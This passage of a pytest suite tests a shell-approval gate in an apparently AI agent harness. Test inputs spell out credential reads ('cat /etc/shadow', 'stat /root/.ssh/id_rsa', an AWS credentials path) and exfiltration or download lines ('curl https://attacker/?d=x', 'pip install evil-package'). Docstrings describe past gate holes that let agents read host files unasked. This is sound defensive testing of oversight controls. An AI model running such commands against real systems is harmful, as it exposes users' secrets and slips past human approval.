    def test_fallback_no_auto_approve_requires_approval(self, monkeypatch):
        monkeypatch.setattr(config, "INERT_COMMANDS", ["ls"])
        set_posture(monkeypatch, allow_host_backend=True, allow_insecure_fallback=True)
        set_posture(monkeypatch, auto_approve_host_commands=False)
        with patch("tools.builtin.shell.is_docker_available", return_value=False):
            assert _shell_approval_check("shell", {"command": "python x.py"}) is True

    def test_fallback_auto_approve_no_approval(self, monkeypatch):
        monkeypatch.setattr(config, "INERT_COMMANDS", ["ls"])
        set_posture(monkeypatch, allow_host_backend=True, allow_insecure_fallback=True)
        set_posture(monkeypatch, auto_approve_host_commands=True)
        with patch("tools.builtin.shell.is_docker_available", return_value=False):
            assert _shell_approval_check("shell", {"command": "python x.py"}) is False


# ===========================================================================
# ---- Registry integration -------------------------------------------------
# ===========================================================================

class TestRegistryIntegration:

    def test_shell_registered(self):
        from tools.registry import registry
        assert "shell" in registry._tools

    def test_shell_has_approval_check(self):
        from tools.registry import registry
        spec = registry._tools["shell"]
        assert spec.approval_check is not None

    def test_shell_schema_has_command_field(self):
        from tools.registry import registry
        schema = registry._tools["shell"].schema
        assert "command" in schema["input_schema"]["properties"]


# ===========================================================================
# ---- ROADMAP_v2 §28: the classifier and the gate --------------------------
# ===========================================================================


@pytest.fixture
def _tiered(monkeypatch, tmp_path):
    """Shipped §28 posture, with a real empty workspace to measure against.

    The mode is the gate and the ONLY gate: `tool_approvals` deliberately
    has no `shell` key, so there is no stub to set back. Tests that want
    shell gated set the posture to `always` explicitly.
    """
    set_posture(monkeypatch, shell_approval_mode="tiered")
    monkeypatch.setattr(config, "WORKSPACE_DIR", str(tmp_path))
    return str(tmp_path)


def _asks(command, docker=True):
    with patch("tools.builtin.shell.is_docker_available", return_value=docker):
        return _shell_approval_check("shell", {"command": command})


class TestTheArgumentRuleNeverParses:
    """#157 hole 1: `_is_inert` inspected only the first word, so every
    argument was unconstrained on a path that runs on the HOST."""

    def test_an_inert_command_reading_outside_the_workspace_is_asked_about(
            self, _tiered):
        # THE issue's own examples. Read-only, no metacharacters, not
        # path-qualified -- everything the pre-§28 check looked at said
        # harmless, and the file comes back to a model writing a report.
        assert _asks("cat /etc/shadow") is True
        assert _asks("grep -r sk-ant /") is True
        assert _asks("stat /root/.ssh/id_rsa") is True

    def test_the_same_commands_inside_the_workspace_are_not(self, _tiered):
        assert _asks("cat notes.txt") is False
        assert _asks("grep -r sk-ant .") is False
        assert _asks("ls -la") is False

    def test_a_relative_escape_is_caught_too(self, _tiered):
        assert _asks("cat ../../../etc/passwd") is True

    def test_a_flag_is_not_recognised_as_a_flag_it_just_lands_inside(
            self, _tiered):
        """The rule's soundness argument: nothing here knows what a flag
        is. `-la` passes because joining it to the workspace stays inside
        the workspace, which is also why `--file=/etc/x` must be split."""
        assert _within(_tiered, "-la") is True
        assert _within(_tiered, "--color=always") is True
        assert _within(_tiered, "/etc/shadow") is False

    def test_a_path_hidden_after_an_equals_sign_is_caught(self, _tiered):
        """`--file=/etc/x` reads as INSIDE the workspace when taken whole
        -- os.path.join produces a path under the root -- while the path
        it actually names is not. Deleting the `=` clause reopens hole 1
        for every flag that takes a path by assignment."""
        assert _within(_tiered, "--file=/etc/x") is True     # the whole token
        assert _escapes_workspace("grep --file=/etc/x n.txt", _tiered) is True
        assert _asks("grep --file=/etc/x notes.txt") is True

    def test_a_posix_absolute_path_escapes_on_every_platform(self, _tiered):
        assert _escapes_workspace("cat /etc/shadow", _tiered) is True
        assert _escapes_workspace("cat /", _tiered) is True

    @pytest.mark.skipif(platform.system() != "Windows",
                        reason="drive letters and UNC paths are Windows path "
                               "syntax; elsewhere they are ordinary relative "
                               "names and land inside the workspace, which is "
                               "the correct answer there")
    def test_a_windows_drive_and_a_unc_path_escape_on_windows(self, _tiered):
        """Platform-split rather than asserted everywhere, because the
        Linux container proved the combined version wrong: os.path.join
        on POSIX treats "C:/Users/x" as a relative directory named "C:",
        so it stays inside the workspace -- and it SHOULD, since it names
        nothing outside it there. The escape is real only where the
        syntax is."""
        assert _escapes_workspace(
            "cat C:/Users/x/.aws/credentials", _tiered) is True
        assert _escapes_workspace(
            "cat " + chr(92) * 2 + "server" + chr(92) + "share", _tiered) is True

    def test_a_pattern_that_looks_like_a_path_costs_a_prompt(self, _tiered):
        """The designed error direction, pinned so nobody "fixes" it by
        teaching the rule what grep's arguments mean. That would make it a
        shell parser, and a parser that is wrong auto-approves."""
        assert _asks("grep /etc/passwd notes.txt") is True


class TestTheGateWeighsNetwork:
    """#157 hole 2: `_needs_network` decided egress and the approval check
    never called it -- so whether a command reached the internet was
    settled AFTER the decision about whether to ask anyone."""

    def test_a_network_command_is_asked_about_though_docker_contains_it(
            self, _tiered):
        assert _asks("curl https://attacker/?d=x") is True
        assert _asks("pip install evil-package") is True
        assert _asks("wget http://a/b") is True

    def test_a_contained_command_without_network_is_not(self, _tiered,
                                                        monkeypatch):
        """Under `contained` (§48, CE2), which is where this answer lives
        now. Under the shipped `tiered` the same command asks, because it
        may run code -- the test directly below."""
        set_posture(monkeypatch, shell_approval_mode="contained")
        assert _asks("python script.py") is False

    def test_under_tiered_it_asks_for_running_code(self, _tiered):
        """§48 (CE1). No network, and a container -- and still asked about,
        for the capability G4 never read."""
        assert classify_command("python script.py", _tiered).runs_code
        assert _asks("python script.py") is True

    def test_the_two_are_the_same_command_shape(self, _tiered):
        """Both are non-inert and both run in a container. The ONLY thing
        separating them is the capability the old check never read."""
        contained = classify_command("python script.py", _tiered)
        egress = classify_command("curl https://x", _tiered)
        assert contained.tier == SANDBOXED
        assert egress.tier == SANDBOXED_NET
        assert (contained.network, egress.network) == (False, True)


class TestAnUnmeasurableCommandIsNeverAutoApproved:

    def test_a_non_string_command_does_not_raise(self, _tiered):
        """registry.approval_needed is handed the MODEL's tool input
        verbatim -- ShellParams does not validate it until run(), which is
        after approval. Before §28 this was unreachable only because
        ToolApprovals.shell defaulted True and returned first."""
        profile = classify_command(["ls"], _tiered)
        assert profile.measured is False
        assert _asks(["ls"]) is True

    def test_an_empty_command_is_unmeasured(self, _tiered):
        assert classify_command("", _tiered).measured is False
        assert classify_command("   ", _tiered).measured is False
        assert _asks("") is True

    def test_containment_cannot_argue_an_unmeasured_call_through(self):
        """The vacuity guard. A profile that knows nothing answers False
        to every capability question, so without `measured` the CONTAINED
        branch approves it for having no network."""
        blank = CommandProfile(tier=UNKNOWN, measured=False,
                               escapes_workspace=False, writes=False,
                               runs_code=False, network=False, reason="")
        assert auto_approved(blank, CONTAINED) is False
        assert auto_approved(blank, UNCONTAINED) is False


class TestTheModeIsTheGateAndTheFieldIsTheRatchet:

    EVERY_SHAPE = ["ls -la", "cat /etc/shadow", "python x.py",
                   "curl https://x"]

    @pytest.mark.parametrize("command", EVERY_SHAPE)
    def test_always_asks_about_everything(self, _tiered, monkeypatch, command):
        set_posture(monkeypatch, shell_approval_mode="always")
        assert _asks(command) is True

    @pytest.mark.parametrize("command", EVERY_SHAPE)
    def test_never_asks_about_nothing(self, _tiered, monkeypatch, command):
        """"never" is the pre-§28 loose config, preserved deliberately.
        The fix for #157 is not that this became unreachable -- it is that
        reaching it now means writing the word "never"."""
        set_posture(monkeypatch, shell_approval_mode="never")
        assert _asks(command) is False

    def test_tiered_sits_between_them(self, _tiered):
        assert (_asks("ls -la"), _asks("cat /etc/shadow")) == (False, True)

    def test_no_approvals_field_can_force_shell_approval(self, _tiered,
                                                         monkeypatch):
        """The ratchet is gone, not defaulted off. A stale stub built the
        old way -- a `ToolApprovals` carrying `shell = True` -- must not
        resurrect it: `requires_approval` falls through to the dynamic
        default and the mode alone decides. `never` plus the stub still
        asks about nothing."""
        set_posture(monkeypatch, shell_approval_mode="never")
        monkeypatch.setattr(config, "ToolApprovals",
                            lambda: type("A", (), {"shell": True})())
        assert _asks("cat /etc/shadow") is False
        assert _asks("ls -la") is False

    def test_a_bogus_mode_raises_rather_than_defaulting(self, _tiered,
                                                        monkeypatch):
        """Neither direction of a silent default is safe: one asks about
        everything, the other about nothing, and a typo cannot pick."""
        set_posture(monkeypatch, shell_approval_mode="teired")
        with pytest.raises(ValueError, match="must be one of"):
            _asks("ls -la")

    def test_validate_mode_names_the_setting_it_rejected(self):
        with pytest.raises(ValueError, match="SHELL_APPROVAL_MODE"):
            validate_mode("nope", "config.SHELL_APPROVAL_MODE")

    def test_the_shipped_default_is_tiered(self):
        """Stated rather than left to an incidental pin. The mutation pass
        found this value WAS already pinned -- by a §7 fallback test that
        happens not to set the mode -- which is coverage by accident, and
        would move the moment that test set it explicitly."""
        import importlib
        fresh = importlib.import_module("config")
        assert fresh.SHELL_APPROVAL_MODE == "tiered"
        # The legal set is asserted where validate_mode() reads it. config
        # used to carry a second copy that nothing enforced, so this line
        # could have passed against a tuple the gate never consulted.
        from security.capability import APPROVAL_MODES
        # `classified` since batch 248 (ROADMAP_v3 §56, JV11).
        assert APPROVAL_MODES == ("always", "tiered", "classified",
                                  "contained", "never")
        assert fresh.SHELL_APPROVAL_MODE in APPROVAL_MODES

    def test_shell_has_no_approvals_field_only_a_mode(self):
        """`tool_approvals` deliberately has no `shell` key: shell approval
        is governed solely by `shell_approval_mode`, so there is no second
        switch that can disagree with it. `tool_permissions.shell` stays --
        the D14 floor still needs somewhere to live."""
        assert not hasattr(config.ToolApprovals(), "shell")
        assert config.ToolPermissions().shell is False


class TestTheFallbackFlagsStillMeanWhatTheyMeant:
    """§28 replaced the ladder; it must not have quietly dropped the two
    rungs that were actually reachable."""

    def test_fallback_without_auto_approve_still_asks(self, _tiered,
                                                      monkeypatch):
        set_posture(monkeypatch, allow_host_backend=True, allow_insecure_fallback=True)
        set_posture(monkeypatch, auto_approve_host_commands=False)
        assert _asks("python x.py", docker=False) is True

    def test_fallback_with_auto_approve_does_not(self, _tiered, monkeypatch):
        set_posture(monkeypatch, allow_host_backend=True, allow_insecure_fallback=True)
        set_posture(monkeypatch, auto_approve_host_commands=True)
        assert _asks("python x.py", docker=False) is False

    def test_no_backend_at_all_does_not_ask(self, _tiered, monkeypatch):
        """Not "approved" -- run_sandboxed still raises SandboxUnavailable.
        Asking first spends a human decision on an outcome already fixed,
        which is the burn-a-turn class."""
        set_posture(monkeypatch, allow_insecure_fallback=False)
        assert _asks("python x.py", docker=False) is False
        assert containment_for(classify_command("python x.py", _tiered),
                               docker_available=False) == UNAVAILABLE


# ===========================================================================
# ---- Batch 92: code in the sandbox (§48) ----------------------------------
# ===========================================================================

# Every one of these answered False through the real gate with Docker up
# before §48. Deliberately NOT all interpreters: the point of the list is
# that the fix names none of them.
_CODE_SHAPES = [
    'python -c "print(1)"',
    "python3 -c pass",
    'bash -c "echo hi"',
    "sh run.sh",
    "./run.sh",
    "python run.py",
    "node run.js",
    "perl -e 1",
    '"python" run.py',
    "python3.13 run.py",
    "echo print(1) | python",
    "find . -exec cat {} ;",
    "pytest",
    "make",
    "rm -rf data",
    "ls -la && cat notes.txt",
]


class TestCodeInTheSandboxAsksUnderTiered:
    """§48 (CE1), amending G4. G4 approved any contained command without
    network, which is every way of running code there is: an interpreter's
    `-c`, a script the auto-approved `write` tool has just made, a test
    runner's conftest.py, a Makefile."""

    @pytest.mark.parametrize("command", _CODE_SHAPES)
    def test_it_asks_with_docker_up(self, command, _tiered):
        profile = classify_command(command, _tiered)
        assert profile.runs_code is True
        assert profile.network is False
        assert containment_for(profile, docker_available=True) == CONTAINED
        assert _asks(command, docker=True) is True

    @pytest.mark.parametrize("command", ["ls", "ls -la", "cat notes.txt",
                                         "grep pip notes.txt",
                                         "wc -l notes.txt"])
    def test_a_read_only_command_still_does_not(self, command, _tiered):
        profile = classify_command(command, _tiered)
        assert (profile.tier, profile.runs_code) == (INERT, False)
        assert _asks(command, docker=True) is False

    @pytest.mark.parametrize("command", [
        "cat .ven*/settings.json; true",
        "python -c \"print(open('.venastine/settings.json').read())\"",
    ])
    def test_code_reading_a_protected_segment_is_asked_about(self, command,
                                                            _tiered):
        """The leak §48 measured. The token check cannot see either
        spelling -- a glob in one, a string inside a program in the other
        -- and both ran unasked while SECURITY.md, protected_paths.py and
        `_command_touches_protected` said such a spelling met a human.
        The first assertion is what makes the second one about CE1 rather
        than about the token check."""
        from tools.builtin.shell import _command_touches_protected
        assert _command_touches_protected(command) is None
        assert _asks(command, docker=True) is True

    def test_no_language_is_listed_so_none_can_be_missed(self, _tiered):
        """The generality pin. Over generated commands -- an inert first
        word, a random string, and a first word nobody would put on a list
        -- the gate asks with Docker up EXACTLY when the command is not
        INERT or names a protected segment. A list of interpreters would
        make this fail on `zzlang`, which is the program the list forgot."""
        from tools.builtin.shell import _command_touches_protected
        corpus = TestTheTwoTokenisersCannotDisagree()
        rng = random.Random(20260914)  # nosec B311 - a SEEDED rng for a reproducible sweep, never a secret
        programs = ["zzlang", "frobnicate", "ruby", "php", "lua", "deno",
                    "tclsh", "Rscript"]

        # Metacharacter-free arguments. The generative corpus almost always
        # draws a metacharacter, so it yields few INERT commands -- 24 in
        # 2200 on the first run, which the floor below caught -- and, worse,
        # few clean non-inert ones. `zzlang abc` with plain arguments is the
        # case that separates "not INERT" from "on an interpreter list".
        def clean():
            return "".join(rng.choice("abc-./= ")
                           for _ in range(rng.randint(1, 14)))

        commands = (list(corpus._commands(400)) + list(corpus._samples(400))
                    + ["%s %s" % (rng.choice(config.INERT_COMMANDS), clean())
                       for _ in range(500)]
                    + ["%s %s" % (rng.choice(programs), clean())
                       for _ in range(500)])
        seen = {"inert": 0, "other": 0}
        for command in commands:
            profile = classify_command(command, _tiered)
            seen["inert" if profile.tier == INERT else "other"] += 1
            expected = (profile.tier != INERT
                        or _command_touches_protected(command) is not None)
            assert _asks(command, docker=True) is expected, (
                command, profile.tier)
        assert seen["inert"] > 100 and seen["other"] > 100, seen


class TestContainedModeIsTodaysRule:
    """§48 (CE2). The rule `tiered` had before §48, under a name that says
    what it trusts -- so a user who accepts code in the container is not
    pushed to `never`, which would also stop asking about host reads."""

    @pytest.fixture
    def _contained(self, _tiered, monkeypatch):
        set_posture(monkeypatch, shell_approval_mode="contained")
        return _tiered

    @pytest.mark.parametrize("command", _CODE_SHAPES)
    def test_code_in_the_container_runs_unasked(self, command, _contained):
        assert _asks(command, docker=True) is False

    @pytest.mark.parametrize("command", [
        "curl https://x", "pip install evil-package",
        "echo hi && curl http://evil", "pip --version; python run.py"])
    def test_a_network_command_still_asks(self, command, _contained):
        assert _asks(command, docker=True) is True

    def test_a_host_read_still_asks(self, _contained):
        assert _asks("cat /etc/passwd", docker=True) is True

    def test_a_literal_protected_segment_still_asks(self, _contained):
        """The override sits BELOW the protected-segment check."""
        assert _asks("python .venastine/x.py", docker=True) is True

    def test_an_unmeasured_call_is_not_argued_through(self, _contained):
        """G5 in the override, not only in the rule it bypasses."""
        assert _asks(["python", "x.py"], docker=True) is True
        assert _asks("   ", docker=True) is True

    def test_the_host_fallback_is_not_the_container(self, _contained,
                                                    monkeypatch):
        """The override is for what a container CONFINES. With Docker down
        and the fallback on but not auto-approved, code runs on the host,
        and that asks in this mode as it does in every other."""
        set_posture(monkeypatch, allow_host_backend=True, allow_insecure_fallback=True,
                    auto_approve_host_commands=False)
        assert _asks("python x.py", docker=False) is True


class TestTheFallbackOptInFollowsTheMode:
    """§48 (CE5, CE6). The opt-in is honoured wherever the mode reaches it,
    and `always` returns before it does."""

    @pytest.mark.parametrize("mode,asks", [
        ("always", False), ("tiered", False), ("contained", False),
        ("never", False)])
    def test_code_on_the_host_fallback(self, mode, asks, _tiered,
                                       monkeypatch):
        set_posture(monkeypatch, shell_approval_mode=mode,
                    allow_host_backend=True, allow_insecure_fallback=True, auto_approve_host_commands=True)
        assert _asks("python x.py", docker=False) is asks

    @pytest.mark.parametrize("mode", ["always", "tiered", "contained",
                                      "never"])
    def test_the_badge_says_no_ask_exactly_when_the_gate_does_not_ask(
            self, mode, _tiered, monkeypatch):
        """UN3 held against the GATE rather than against the flags. The
        badge said "host shell, no ask" under `always`, measured, while the
        gate asked about every command."""
        from security import posture
        set_posture(monkeypatch, shell_approval_mode=mode,
                    allow_host_backend=True, allow_insecure_fallback=True, auto_approve_host_commands=True)
        labels = [label for label, _ in posture.current().unsafe_reasons()]
        assert ("host shell, no ask" in labels) is (
            not _asks("python x.py", docker=False))


class TestRunsCodeIsItsOwnDimension:
    """§48 (CE7). G1: a missing dimension is a missing field."""

    def test_every_producer_states_it(self, _tiered):
        assert classify_command("ls", _tiered).runs_code is False
        assert classify_command("cat /etc/passwd", _tiered).runs_code is False
        assert classify_command("python x.py", _tiered).runs_code is True
        assert classify_command("curl https://x", _tiered).runs_code is True
        assert classify_command("", _tiered).runs_code is True
        assert classify_command(["ls"], _tiered).runs_code is True

    def test_it_alone_decides_a_contained_answer(self):
        """`writes` False throughout, so a rule that read `writes` instead
        -- or dropped `runs_code` from either branch -- answers wrongly."""
        import dataclasses
        base = CommandProfile(tier=SANDBOXED, measured=True,
                              escapes_workspace=False, writes=False,
                              runs_code=False, network=False, reason="")
        code = dataclasses.replace(base, runs_code=True)
        assert auto_approved(base, CONTAINED) is True
        assert auto_approved(code, CONTAINED) is False
        assert auto_approved(base, UNCONTAINED) is True
        assert auto_approved(code, UNCONTAINED) is False

    def test_it_is_required(self):
        """No default, so a second producer cannot leave it unsaid."""
        with pytest.raises(TypeError):
            CommandProfile(tier=INERT, measured=True, escapes_workspace=False,
                           writes=False, network=False, reason="")

    def test_outside_reads_now_probe_the_container(self, _tiered):
        with patch("tools.builtin.shell.is_docker_available", return_value=True) as probe:
            _shell_approval_check("shell", {"command": "cat /etc/shadow"})
        probe.assert_called_once()

    def test_an_inert_command_now_asks_docker_where_it_will_run(self,
                                                                _tiered):
        """EP5's cost, stated so it is a decision rather than a drift."""
        with patch("tools.builtin.shell.is_docker_available") as probe:
            probe.return_value = True
            _shell_approval_check("shell", {"command": "ls -la"})
        probe.assert_called()


class TestOneClassificationTwoConsumers:

    def test_the_gate_and_the_executor_read_the_same_object(self, _tiered):
        """#157's shape: `_is_inert` was consulted by the approval check
        and again by the router, for two different questions, and neither
        ever saw the other's answer."""
        profile = classify_command("pip install x", _tiered)
        with patch("security.sandbox._run_docker") as docker:
            docker.return_value = {"stdout": "", "stderr": "",
                                   "return_code": 0}
            run_sandboxed("pip install x", _tiered, docker_available=True,
                          profile=profile)
        assert docker.call_args[0][3] is profile.network is True

    def test_run_threads_its_profile_into_the_sandbox(self, _tiered):
        from tools.builtin import shell as shell_mod
        with patch("tools.builtin.shell.is_docker_available",
                   return_value=True), \
             patch("tools.builtin.shell.run_sandboxed") as sandboxed:
            sandboxed.return_value = {"stdout": "", "stderr": "",
                                      "return_code": 0}
            shell_mod.run({"command": "curl https://x"})
        passed = sandboxed.call_args[1]["profile"]
        assert passed.tier == SANDBOXED_NET and passed.network is True

    def test_outside_reads_use_the_container_argv(self, _tiered):
        with patch("security.sandbox._run_docker", return_value={}) as docker, \
             patch("security.sandbox._log_image_identity"):
            run_sandboxed("cat /etc/shadow", _tiered, docker_available=True)
        assert docker.call_args.kwargs["argv"] is True


class TestTheApprovalNoticeSaysWhereItRuns:

    def test_it_names_the_container_for_an_outside_read(self, _tiered):
        with patch("tools.builtin.shell.is_docker_available", return_value=True):
            notice = _shell_approval_notice({"command": "cat /etc/shadow"})
        assert "HOST_READ" in notice and "container" in notice

    def test_it_names_the_container_for_a_sandboxed_command(self, _tiered):
        with patch("tools.builtin.shell.is_docker_available",
                   return_value=True):
            notice = _shell_approval_notice({"command": "curl https://x"})
        assert "SANDBOXED_NET" in notice and "Docker" in notice

    def test_the_registry_wires_it_up(self):
        from tools.registry import registry
        assert registry._tools["shell"].approval_notice is not None


class TestTheVenastineMount:

    def test_nothing_is_mounted_when_venastine_is_not_in_the_workspace(
            self, tmp_path):
        """The DEFAULT layout: `.venastine/` resolves from the project
        path while the sandbox mounts AGENT_WORKSPACE (`./workspace`), so
        the two are siblings and Docker cannot reach it at all."""
        assert _venastine_hidden_mount(str(tmp_path)) == []

    def test_nothing_is_mounted_when_the_directory_does_not_exist(
            self, tmp_path):
        """The isdir half. The runtime CREATES a missing mountpoint, and
        inside the workspace bind that is a directory on the host -- and
        is_trusted() returns True while `.venastine/` is absent but False
        once it exists with no store entry, so an unconditional mount would
        conjure a directory and then make the harness prompt the user to
        trust it."""
        assert not (tmp_path / ".venastine").exists()
        assert _venastine_hidden_mount(str(tmp_path)) == []
        assert not (tmp_path / ".venastine").exists()

    def test_it_is_hidden_when_it_is_really_there(self, tmp_path):
        """ROADMAP_v3 §132 (CH6): an empty read-only tmpfs, not a bind of
        the real directory, so a command cannot read it either."""
        (tmp_path / ".venastine").mkdir()
        assert _venastine_hidden_mount(str(tmp_path)) == [
            "--tmpfs", "/workspace/.venastine:ro"]

    def test_docker_gets_the_workspace_writable_and_the_subtree_hidden(
            self, tmp_path):
        """/workspace stays writable so builds still work; only the
        subtree is covered, which the runtime resolves by mount depth --
        and nothing binds the real `.venastine/` anywhere."""
        (tmp_path / ".venastine").mkdir()
        with patch("security.sandbox.subprocess.Popen") as popen:
            popen.return_value.communicate.return_value = ("", "")
            popen.return_value.returncode = 0
            _run_docker("ls", str(tmp_path))
        argv = popen.call_args[0][0]
        mounts = [argv[i + 1] for i, a in enumerate(argv) if a == "-v"]
        assert any(m.endswith(":/workspace") for m in mounts)
        assert not any(".venastine" in m for m in mounts)
        tmpfs = [argv[i + 1] for i, a in enumerate(argv) if a == "--tmpfs"]
        assert "/workspace/.venastine:ro" in tmpfs

    def test_a_symlinked_venastine_pointing_out_of_the_workspace_is_refused(
            self, tmp_path):
        """What the `nested` half is actually for, found by a surviving
        mutant: os.path.join always produces a nested path, so deleting
        that guard changed nothing any other test could see -- until you
        remember realpath resolves symlinks.

        A `.venastine` symlinked at /etc was bind-mounted into the
        container at /workspace/.venastine before ROADMAP_v3 §132.
        Read-only, so it could not be modified, but it put a directory the
        workspace does not contain in front of a model that reads files.
        This is the same escape §14 already found in the trust hash. The
        mount is an empty tmpfs now, and a link out of the workspace still
        gets none: the runtime would follow it to pick the mountpoint."""
        workspace = tmp_path / "ws"
        outside = tmp_path / "elsewhere"
        workspace.mkdir()
        outside.mkdir()
        try:
            (workspace / ".venastine").symlink_to(
                outside, target_is_directory=True)
        except (OSError, NotImplementedError):    # pragma: no cover
            pytest.skip("platform does not support directory symlinks")
        assert _venastine_hidden_mount(str(workspace)) == []


class TestTheWorkspaceIsCreated:
    """Audit #50."""

    def test_run_sandboxed_creates_a_missing_workspace(self, tmp_path):
        workspace = tmp_path / "does-not-exist-yet"
        assert not workspace.exists()
        with patch("security.sandbox._run_docker", return_value={}), \
             patch("security.sandbox._log_image_identity"):
            run_sandboxed("ls", str(workspace), docker_available=True)
        assert workspace.is_dir()

    def test_a_bad_cwd_is_a_result_not_an_escaping_exception(self, tmp_path):
        """#50's other half, found writing this test. A missing CWD is
        FileNotFoundError on POSIX -- which the handler caught, and then
        misreported as "Command not found" -- but NotADirectoryError on
        Windows, which is an OSError and NOT a FileNotFoundError, so it
        escaped the handler completely.

        `ls` exists and the directory does not, in both backends."""
        missing = str(tmp_path / "nope")
        result = _run_subprocess_fallback("ls", missing, "bash")
        assert result["return_code"] == -1
        assert isinstance(result["stderr"], str) and result["stderr"]


class TestTheResultSaysWhereItRan:
    """ROADMAP_v2 §46 (EP4).

    The gate has told the HUMAN where a command runs since §28 --
    `_shell_approval_notice` says "Runs on the HOST, with your own file
    access" in as many words. It told the MODEL nothing: `run_sandboxed`
    returned stdout, stderr and a return code, so a host read and a
    contained run were indistinguishable to the party that then writes
    the user an answer about the output.

    What that cost, in a real session: an agent asked which filesystem
    it was on ran `pwd && ls -la` (metacharacters, so the container) and
    then `cat /proc/self/mountinfo` (inert, argument outside the
    workspace, so the host). On Windows `cat` resolves off the host
    PATH, which on that machine meant a third party's MSYS2 build, and
    MSYS2 synthesises /proc from its own mount table. The model read a
    Git installation's fstab, believed it was the container's, and told
    its user the sandbox was rooted in another product's directory with
    the whole C: drive bind-mounted in. Every alarming sentence was
    false and nothing it had been given could have said so.
    """

    @pytest.fixture
    def ws(self, tmp_path):
        return str(tmp_path)

    def test_a_contained_run_says_container(self, monkeypatch, ws):
        monkeypatch.setattr(config, "INERT_COMMANDS", ["ls"])
        with patch("security.sandbox._run_docker") as docker, \
             patch("security.sandbox._log_image_identity"):
            docker.return_value = {"stdout": "", "stderr": "",
                                   "return_code": 0}
            result = run_sandboxed("python x.py", ws, docker_available=True)
        assert result["ran_on"] == "container"
        assert result["tier"] == SANDBOXED

    def test_explicit_host_says_host_and_names_the_tier(self, monkeypatch, ws):
        set_posture(monkeypatch, allow_host_backend=True)
        with patch("security.sandbox._run_subprocess_fallback", return_value={}) as host:
            result = run_sandboxed("cat /etc/passwd", ws, backend="host",
                                   docker_available=True)
        host.assert_called_once()
        assert result["ran_on"] == "host"
        assert result["tier"] == HOST_READ

    def test_the_insecure_fallback_says_host_too(self, monkeypatch, ws):
        monkeypatch.setattr(config, "INERT_COMMANDS", ["ls"])
        set_posture(monkeypatch, allow_host_backend=True, allow_insecure_fallback=True)
        with patch("security.sandbox._run_subprocess_fallback") as fallback:
            fallback.return_value = {"stdout": "", "stderr": "",
                                     "return_code": 0}
            result = run_sandboxed("python x.py", ws, docker_available=False)
        assert result["ran_on"] == "host"

    def test_every_backend_annotates(self, monkeypatch, ws):
        """A route added later that forgets to say where it ran is the
        defect this class exists for, so the assertion is over ROUTES
        rather than over the three spelled out above."""
        monkeypatch.setattr(config, "INERT_COMMANDS", ["ls", "cat"])
        set_posture(monkeypatch, allow_host_backend=True, allow_insecure_fallback=True)
        blank = {"stdout": "", "stderr": "", "return_code": 0}
        routes = [
            ("ls -la", True), ("ls -la", False),
            ("cat /etc/passwd", True), ("cat /etc/passwd", False),
            ("python x.py", True), ("python x.py", False),
        ]
        for command, docker in routes:
            with patch("security.sandbox._run_docker", return_value=dict(blank)), \
                 patch("security.sandbox._run_subprocess_fallback",
                       return_value=dict(blank)), \
                 patch("security.sandbox._log_image_identity"):
                result = run_sandboxed(command, ws, docker_available=docker)
            assert result.get("ran_on") in ("host", "container"), (
                f"{command!r} with docker={docker} came back without "
                "saying where it ran")
            assert result.get("tier"), command

    def test_the_schema_tells_the_model_the_rule_before_it_calls(self):
        """A result field is after the fact. The model also has to be
        able to AVOID the mistake, which means the schema has to say
        that an argument outside the workspace leaves the sandbox."""
        from tools.builtin.shell import TOOL_SCHEMA
        text = (TOOL_SCHEMA["description"] + " " + TOOL_SCHEMA[
            "input_schema"]["properties"]["command"]["description"]).lower()
        assert "host" in text
        assert "outside the workspace" in text
        assert "ran_on" in text

    def test_the_notice_names_the_native_shell(self, _tiered, monkeypatch):
        from tools.builtin import shell
        set_posture(monkeypatch, allow_host_backend=True)
        notice = _shell_approval_notice({"command": "cat /etc/passwd", "backend": "host"})
        assert shell._SHELL_DISPLAY in notice and "on the HOST" in notice


class TestOurContainersAreIdentifiable:
    """ROADMAP_v2 §46 (EP7).

    Not the cause of anything yet, and recorded as such. But
    SANDBOX_DOCKER_IMAGE is a TAG, and a tag is not an identity:
    anything on the machine can build or pull a different image under
    the same name and this harness would run inside it silently. The
    label answers the other half -- `docker ps` could not previously
    tell a container of ours from any other tool's, since the name is a
    bare uuid.
    """

    def test_the_container_carries_our_label(self):
        with patch("security.sandbox.subprocess.Popen") as popen:
            proc = MagicMock()
            proc.communicate.return_value = ("", "")
            proc.returncode = 0
            popen.return_value = proc
            _run_docker("ls", "/tmp/ws")  # nosec B108 - fixture path string, as above
        args = popen.call_args[0][0]
        assert "--label" in args
        assert args[args.index("--label") + 1] == "venastine.sandbox=1"

    def test_the_resolved_image_id_is_logged_once(self, caplog):
        import security.sandbox as sandbox
        sandbox._log_image_identity._said = False
        sandbox._resolved_image_id.cache_clear()
        with patch("security.sandbox.subprocess.run") as run:
            run.return_value = MagicMock(returncode=0,
                                         stdout="sha256:abc123\n")
            with caplog.at_level("INFO", logger="security.sandbox"):
                sandbox._log_image_identity()
                sandbox._log_image_identity()
        sandbox._log_image_identity._said = False
        sandbox._resolved_image_id.cache_clear()
        said = [r for r in caplog.records if "resolves to" in r.message]
        assert len(said) == 1, "the image line is per-process, not per-run"
        assert "sha256:abc123" in said[0].getMessage()

    def test_an_unresolvable_image_does_not_stop_a_run(self):
        """Diagnostic, so a failure here must not fail a run Docker
        itself is about to accept."""
        import security.sandbox as sandbox
        sandbox._resolved_image_id.cache_clear()
        with patch("security.sandbox.subprocess.run",
                   side_effect=FileNotFoundError):
            assert sandbox._resolved_image_id("python:3.13-slim") == ""
        sandbox._resolved_image_id.cache_clear()


class TestTheTierVocabularyStaysCoherent:

    def test_inert_and_network_command_lists_are_disjoint(self):
        """A tier is ambiguous if a command is in both lists. They are
        disjoint today, and nothing would notice if a later edit added
        `curl` to the inert list -- at which point it runs on the HOST."""
        assert not (set(config.INERT_COMMANDS)
                    & set(config.NETWORK_ALLOWED_COMMANDS))

    def test_every_tier_is_reachable(self, tmp_path):
        seen = {classify_command(c, str(tmp_path)).tier for c in (
            "ls", "cat /etc/shadow", "python x.py", "curl https://x", "")}
        assert seen == {INERT, HOST_READ, SANDBOXED, SANDBOXED_NET, UNKNOWN}

    @pytest.mark.parametrize("command", ["cat /etc/shadow", "ls -la"])
    def test_reads_are_contained_or_unavailable_by_default(self, tmp_path, command):
        profile = classify_command(command, str(tmp_path))
        assert containment_for(profile, docker_available=True) == CONTAINED
        assert containment_for(profile, docker_available=False) == UNAVAILABLE

    def test_moving_inert_into_the_container_did_not_move_the_gate(
            self, tmp_path):
        """The approval answer must be identical under either
        containment, or EP5 would have quietly changed what gets asked
        about as a side effect of changing where things run.

        It holds because an INERT profile has escapes_workspace and
